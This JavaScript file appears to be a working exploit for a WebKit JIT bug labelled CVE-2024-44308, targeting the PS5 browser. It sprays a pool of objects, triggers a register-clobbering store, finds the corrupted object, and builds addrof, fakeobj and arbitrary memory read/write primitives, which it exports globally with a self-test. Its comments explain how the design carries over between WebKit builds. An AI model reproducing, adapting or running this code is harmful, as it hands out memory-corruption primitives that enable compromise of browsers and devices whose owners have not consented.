// CVE-2024-44308 — SELF-CALIBRATING WebProcess R/W for PS5 WebKit_1400.
//
// globalThis: cve_addrof(obj)->BigInt, cve_read64(addr)->BigInt, cve_write64(addr,val),
//   cve_fakeobj(addr)->object, cve_ready (bool),
//   cve_calib ("victimIdx=..|npool=..|ok=..").
// All addresses/values are BigInt.
//
// WHY SELF-CALIBRATING: the CVE-2024-44308 slow-path store clobbers a caller-saved register
// whose identity depends on the DFG register allocator, which differs between WebKit builds
// (Sony libSceNKWebKit, bmalloc+gigacage, != OSS jsc, system-malloc, no gigacage). A groom
// that hard-assumes one victim object never lands on a foreign build. Instead a contiguous
// POOL of candidate objects is sprayed; after the single fire the code SCANS the pool for
// whichever object's butterfly was actually overwritten with &writeObj, and builds the
// primitives from that detected pair. Register-allocation-agnostic -> transfers across builds.
//
// R/W is the butterfly primitive (victim.butterfly re-aimed at the target). It is GC-stable
// and reaches the JSValue-cage/MarkedSpace region. It NaN-purifies values whose bit pattern
// is a NaN (object headers, some data); pointers read faithfully. Fully-faithful and
// out-of-cage (module-base/kernel) reads need a gigacage escape (see FINDINGS.md Bug 8) and
// are intentionally NOT bundled here, because the escape is build-specific (gigacage is ON
// on Sony's build, OFF on OSS jsc) and must be calibrated against the live WebProcess.
//
// noInline (jsc only) is a reliability aid, shimmed to a no-op where absent (browser).
if (typeof noInline !== "function") globalThis.noInline = function(){};

var abuf = new ArrayBuffer(0x10);
var f64 = new Float64Array(abuf);
var b64 = new BigUint64Array(abuf);
function f2i(v){ f64[0] = v; return b64[0]; }
function i2f(v){ b64[0] = v; return f64[0]; }

// ---- byte-identical trigger/stack_spray/spray_and_corrupt (DFG reg-alloc must match) ----
function stack_spray(arr) {
    var r0 = arr[0], r1 = arr[1], r2 = arr[2], r3 = arr[3], r4 = arr[4];
    var r5 = arr[5], r6 = arr[6], r7 = arr[7], r8 = arr[8], r9 = arr[9];
    var r10 = arr[10], r11 = arr[11], r12 = arr[12], r13 = arr[13], r14 = arr[14];
    var r15 = arr[15], r16 = arr[16], r17 = arr[17], r18 = arr[18];
    return r0.x + r1.x + r2.x + r3.x + r4.x + r5.x + r6.x + r7.x + r8.x + r9.x
        + r10.x + r11.x + r12.x + r13.x + r14.x + r15.x + r16.x + r17.x + r18.x;
}
noInline(stack_spray);

function trigger(storeVal, fillObjs, writeObj) {
    var ab = new ArrayBuffer(0x100, {"maxByteLength": 0x1000});
    var u32a = new Uint32Array(ab);
    var val = 0;
    var t0 = fillObjs[0]; val += t0.x;
    var t1 = fillObjs[1]; val += t1.x;
    var t2 = fillObjs[2]; val += t2.x;
    var t3 = fillObjs[3]; val += t3.x;
    var t4 = fillObjs[4]; val += t4.x;
    var t5 = fillObjs[5]; val += t5.x;
    u32a[3] = storeVal[0];
    t0.p4 = writeObj; t1.p4 = writeObj; t2.p4 = writeObj;
    t3.p4 = writeObj; t4.p4 = writeObj; t5.p4 = writeObj;
    return val;
}
noInline(trigger);

function spray_and_corrupt(sprayVal, storeVal, fillObjs, writeObj) {
    stack_spray(sprayVal);
    return trigger(storeVal, fillObjs, writeObj);
}
noInline(spray_and_corrupt);

// ---- self-calibrating groom ----
var expectedObj = { x: 1, y: 2, p3: 3, p4: 4, p5: 5, p6: 6 };   // 6 inline props -> p4 @ 0x28
expectedObj[0] = 1.1;
var NPOOL = 48;
var pool = new Array(NPOOL);
for (var gi = 0; gi < NPOOL; gi++) { var _o = { x: 0x1, y: 0x1000 }; _o[0]=1.1; _o[1]=1.1; _o[2]=1.1; pool[gi]=_o; }
var writeObj = { x: 0x1, y: 0x1000 }; writeObj[0] = 1.1;
var fillers = new Array(0x20).fill(expectedObj);
var sprayArr = pool;
var storeValArr = new Array(0x10);

storeValArr[0] = 1.0;
for (var wi = 0; wi < 0x1000; wi++) spray_and_corrupt(sprayArr, storeValArr, fillers, writeObj);
storeValArr[0] = 0xffffffff;
spray_and_corrupt(sprayArr, storeValArr, fillers, writeObj);

// ---- detect the corrupted pool object (its [2] now reads writeObj.x, NaN-boxed) ----
var DBL_OFF = 0x2000000000000n;                 // JSValue DoubleEncodeOffset
var SENT = 0x1337133713371337n;
writeObj.x = i2f(SENT);
var victim = null, vidx = -1;
for (var sj = 0; sj < NPOOL; sj++) {
    if (f2i(pool[sj][2]) === (SENT + DBL_OFF)) { victim = pool[sj]; vidx = sj; break; }
}
globalThis.cve_ready = !!victim;
globalThis.cve_calib = "victimIdx=" + vidx + "|npool=" + NPOOL + "|ok=" + (victim ? 1 : 0);

// ---- GC-stable butterfly primitives from the detected victim/writeObj pair ----
// victim.butterfly == &writeObj, so victim[2] aliases writeObj.x and victim[1] aliases
// writeObj's butterfly pointer. Both the alias and writeObj survive GC (non-moving heap).
function addrof(o){ writeObj.x = o; return f2i(victim[2]); }
function fakeobj(a){ victim[2] = i2f(a); return writeObj.x; }
function bread(a){ var t = victim[1]; victim[1] = i2f(a); var v = f2i(writeObj[0]); victim[1] = t; return v; }
function bwrite(a, v){ var t = victim[1]; victim[1] = i2f(a); writeObj[0] = i2f(v); victim[1] = t; }

globalThis.cve_addrof  = function(obj){ return addrof(obj); };
globalThis.cve_fakeobj = function(a){ return fakeobj(a); };
globalThis.cve_read64  = function(a){ return bread(a); };
globalThis.cve_write64 = function(a, v){ bwrite(a, v); };

if (globalThis.CVE_SELFTEST !== false) {
    var out = (typeof print === "function") ? print : function(){};
    function hx(v){ try { return "0x"+v.toString(16); } catch(e){ return ""+v; } }
    out("[calib] " + globalThis.cve_calib);
    if (!globalThis.cve_ready) { out("[selftest] NOT READY"); }
    else {
        // addrof: a known object; verify it is a canonical (non-float) pointer
        var probe = {};
        var pa = cve_addrof(probe);
        out("[selftest] addrof({}) = " + hx(pa) + " canonical=" + ((pa & 0xffff000000000000n) === 0n));
        // read/write round-trip at a controllable address (a double array's butterfly, non-NaN)
        var scratch = [1.1, 2.2, 3.3]; scratch[0] = 4.4;            // de-CoW
        var sBut = cve_read64(cve_addrof(scratch) + 0x8n);          // butterfly pointer (faithful)
        var before = cve_read64(sBut);
        cve_write64(sBut, 0x41424344454647n);                      // non-NaN value
        var after = cve_read64(sBut);
        out("[selftest] read/write butterfly: before=" + hx(before) + " after=" + hx(after)
            + " WRITE match=" + (after === 0x41424344454647n) + " JSview scratch[0]=" + scratch[0]);
    }
    out("DONE");
}

// on-console readiness beacon (does not touch the groom internals)
try {
  if (typeof beacon === "function") {
    var _aoDiag = "n/a";
    try { if (globalThis.cve_ready) { _aoDiag = "0x" + cve_addrof({}).toString(16); } } catch (e) { _aoDiag = "ao-err"; }
    beacon("CVE_PRIM ready=" + (globalThis.cve_ready ? 1 : 0) + "|" + globalThis.cve_calib + "|ao=" + _aoDiag);
  }
} catch (e) {}
